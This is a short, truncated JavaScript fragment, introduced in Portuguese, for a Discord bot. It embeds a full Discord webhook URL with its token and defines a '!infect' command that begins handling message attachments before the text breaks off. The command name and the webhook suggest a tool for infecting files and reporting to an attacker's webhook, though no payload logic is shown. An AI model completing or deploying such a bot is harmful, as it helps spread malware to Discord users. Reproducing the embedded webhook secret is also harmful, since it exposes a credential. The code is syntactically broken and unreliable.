código:```javascript
const Discord = require('discord.js');
const express = require('express');
const multer = require('multer');const fs = require('fs');
const crypto = require('crypto');
const Webhook = require('discord-webhook-node');  const webhook = new Webhook('https://discord.com/api/webhooks/1400630690269364284/cfP1J2-1f_g6zwgzeZMpA9b7MSo5WI_wZcmRD_lnmewsJ7ymu3B97TZONjme5eE2rb2V');  // Substitua WEBHOOK_URL pelo URL do seu webhook const app = express();const client = new Discord.Client();const upload = multer({ dest: 'uploads/' });  client.on('ready', ()=> { console.log(Logado como${client.user.tag}!); });client.on('message', async message => { if (message.content.startsWith('!infect')){ const attachment = message.attachments.
